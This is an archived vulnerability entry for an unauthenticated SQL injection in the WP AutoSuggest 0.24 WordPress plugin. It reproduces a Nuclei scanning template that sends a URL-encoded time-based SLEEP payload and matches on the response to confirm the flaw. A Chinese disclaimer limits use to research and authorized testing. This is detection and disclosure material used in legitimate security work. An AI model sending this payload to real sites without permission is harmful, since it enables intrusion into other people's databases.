---
title: 'wp-autosuggest-sql-injection: WP AutoSuggest 0.24 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: WP AutoSuggest
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-autosuggest-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/jQ9qJnZoQPeN1RaRtavD4LkwKGuLuWEsVhN-6AN_dTqOuUHZYA-mCI41k_5qDAem38sjS2pO4QS5u6O0TxNPxDSda_kNQKi7m_Ax59M
references:
- https://wpscan.com/vulnerability/01d2cea9-46ba-4d89-9fe9-056917f7a7f8/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-wp-autosuggest-sql-injection-0-24/
- https://patchstack.com/database/wordpress/plugin/wp-autosuggest/vulnerability/wordpress-wp-autosuggest-plugin-0-24-unauthenticated-sql-injection-sqli-vulnerability
- https://www.exploit-db.com/exploits/45977
- https://wpscan.com/plugin/wp-autosuggest/
---

# wp-autosuggest-sql-injection: WP AutoSuggest 0.24 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jQ9qJnZoQPeN1RaRtavD4LkwKGuLuWEsVhN-6AN_dTqOuUHZYA-mCI41k_5qDAem38sjS2pO4QS5u6O0TxNPxDSda_kNQKi7m_Ax59M) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WP AutoSuggest
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The wp-autosuggest WordPress plugin was affected by an Unauthenticated SQL Injection security vulnerability.

## PoC

```yaml
id: wp-autosuggest-sql-injection

info:
  name: WP AutoSuggest 0.24 - SQL Injection
  author: theamanrawat
  severity: critical
  description: |
    The wp-autosuggest WordPress plugin was affected by an Unauthenticated SQL Injection security vulnerability.
  reference:
    - https://wpscan.com/vulnerability/9188
    - https://wordpress.org/plugins/wp-autosuggest/
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
  tags: time-based-sqli,wp-plugin,wp,wp-autosuggest,wpscan,sqli,wordpress,vuln

http:
  - raw:
      - |
        @timeout: 20s
        GET /wp-content/plugins/wp-autosuggest/autosuggest.php?wpas_action=query&wpas_keys=1%27%29%2F%2A%2A%2FAND%2F%2A%2A%2F%28SELECT%2F%2A%2A%2F5202%2F%2A%2A%2FFROM%2F%2A%2A%2F%28SELECT%28SLEEP%286%29%29%29yRVR%29%2F%2A%2A%2FAND%2F%2A%2A%2F%28%27dwQZ%27%2F%2A%2A%2FLIKE%2F%2A%2A%2F%27dwQZ HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'duration>=6'
          - 'status_code == 200'
          - 'contains(content_type, "text/xml")'
          - 'contains(body, "<results>")'
        condition: and
# digest: 4b0a00483046022100d8f79fa87a65603aad3b02c404d2a066428cb491c3d9007b25a2355582123f400221009e5d8960cfc5701147be6b1a532a4b0998db8bea291f21689bdc9e8b65675298:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-autosuggest-sql-injection-wp-autosuggest-0-24-sql-injection.yaml`](../../pocs/2025/2025_wp-autosuggest-sql-injection-wp-autosuggest-0-24-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-autosuggest-sql-injection.yaml
- https://wpscan.com/vulnerability/01d2cea9-46ba-4d89-9fe9-056917f7a7f8/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-wp-autosuggest-sql-injection-0-24/
- https://patchstack.com/database/wordpress/plugin/wp-autosuggest/vulnerability/wordpress-wp-autosuggest-plugin-0-24-unauthenticated-sql-injection-sqli-vulnerability
- https://www.exploit-db.com/exploits/45977
- https://wpscan.com/plugin/wp-autosuggest/
